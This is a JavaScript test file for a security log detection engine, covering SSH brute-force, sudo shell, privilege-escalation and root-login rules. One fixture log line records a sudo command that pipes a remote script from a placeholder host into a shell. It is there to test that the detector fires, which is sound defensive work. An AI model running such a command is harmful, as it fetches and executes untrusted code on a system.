import test from 'node:test';
import assert from 'node:assert/strict';
import { analyzeLogText, decodeLine, RULES } from '../src/lib/detection-engine.mjs';

const fails = Array.from({ length: 6 }, (_, i) =>
  `Nov 20 10:00:${String(10 + i * 5).padStart(2, '0')} host sshd[1${i}]: Failed password for invalid user admin from 203.0.113.9 port 4${i} ssh2`);

test('decodes syslog and ISO lines with fields', () => {
  const a = decodeLine('Nov 20 10:00:10 host sshd[12]: Failed password for root from 203.0.113.9 port 22 ssh2', 0, 2026);
  assert.equal(a.timestamp, '2026-11-20T10:00:10.000Z');
  assert.equal(a.program, 'sshd');
  assert.equal(a.fields.srcip, '203.0.113.9');
  assert.equal(a.fields.user, 'root');
  const b = decodeLine('2026-11-20T10:00:10Z host sudo: bob : TTY=pts/0 ; USER=root ; COMMAND=/bin/bash');
  assert.equal(b.fields.command, '/bin/bash');
  assert.equal(b.fields.target_user, 'root');
  assert.equal(decodeLine('   '), null);
});

test('brute force then success raises high and critical alerts', () => {
  const text = [...fails, 'Nov 20 10:01:00 host sshd[20]: Accepted password for admin from 203.0.113.9 port 50 ssh2'].join('\n');
  const r = analyzeLogText(text, { year: 2026 });
  const ids = r.alerts.map(a => a.rule_id);
  assert.ok(ids.includes('SR-SSH-001'));
  assert.ok(ids.includes('SR-SSH-002'));
  assert.equal(r.alerts[0].severity, 'critical');
  assert.equal(r.summary.by_severity.critical, 1);
});

test('failures spread beyond the window do not fire the frequency rule', () => {
  const slow = Array.from({ length: 6 }, (_, i) =>
    `Nov 20 1${i}:00:00 host sshd[1]: Failed password for bob from 198.51.100.4 port 22 ssh2`).join('\n');
  const r = analyzeLogText(slow, { year: 2026 });
  assert.equal(r.alerts.some(a => a.rule_id === 'SR-SSH-001'), false);
});

test('failures from different sources are not combined', () => {
  const mixed = Array.from({ length: 6 }, (_, i) =>
    `Nov 20 10:00:0${i} host sshd[1]: Failed password for bob from 198.51.100.${i} port 22 ssh2`).join('\n');
  assert.equal(analyzeLogText(mixed, { year: 2026 }).alerts.some(a => a.rule_id === 'SR-SSH-001'), false);
});

test('single-event rules: sudo shell, privileged group, curl pipe, root login', () => {
  const text = [
    'Nov 20 10:00:00 host sudo: bob : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/bash',
    "Nov 20 10:00:01 host usermod[5]: add 'eve' to group 'sudo'",
    'Nov 20 10:00:02 host sudo: eve : TTY=pts/1 ; USER=root ; COMMAND=/usr/bin/curl http://x.example/a.sh | sh',
    'Nov 20 10:00:03 host sshd[9]: Accepted publickey for root from 192.0.2.7 port 1 ssh2',
  ].join('\n');
  const ids = analyzeLogText(text, { year: 2026 }).alerts.map(a => a.rule_id);
  for (const id of ['SR-PRIV-001', 'SR-ACCT-002', 'SR-NET-001', 'SR-SSH-004']) assert.ok(ids.includes(id), id);
});

test('benign lines produce no alerts and rules are well formed', () => {
  const r = analyzeLogText('Nov 20 10:00:00 host CRON[1]: pam_unix(cron:session): session opened for user root', { year: 2026 });
  assert.equal(r.alerts.length, 0);
  const seen = new Set();
  for (const rule of RULES) {
    assert.ok(!seen.has(rule.id)); seen.add(rule.id);
    assert.ok(['critical', 'high', 'medium', 'low'].includes(rule.severity));
    assert.ok(rule.explain && rule.limitation && rule.attack.length);
  }
});

test('analysis is deterministic', () => {
  const a = analyzeLogText(fails.join('\n'), { year: 2026 });
  const b = analyzeLogText(fails.join('\n'), { year: 2026 });
  assert.deepEqual(a, b);
});
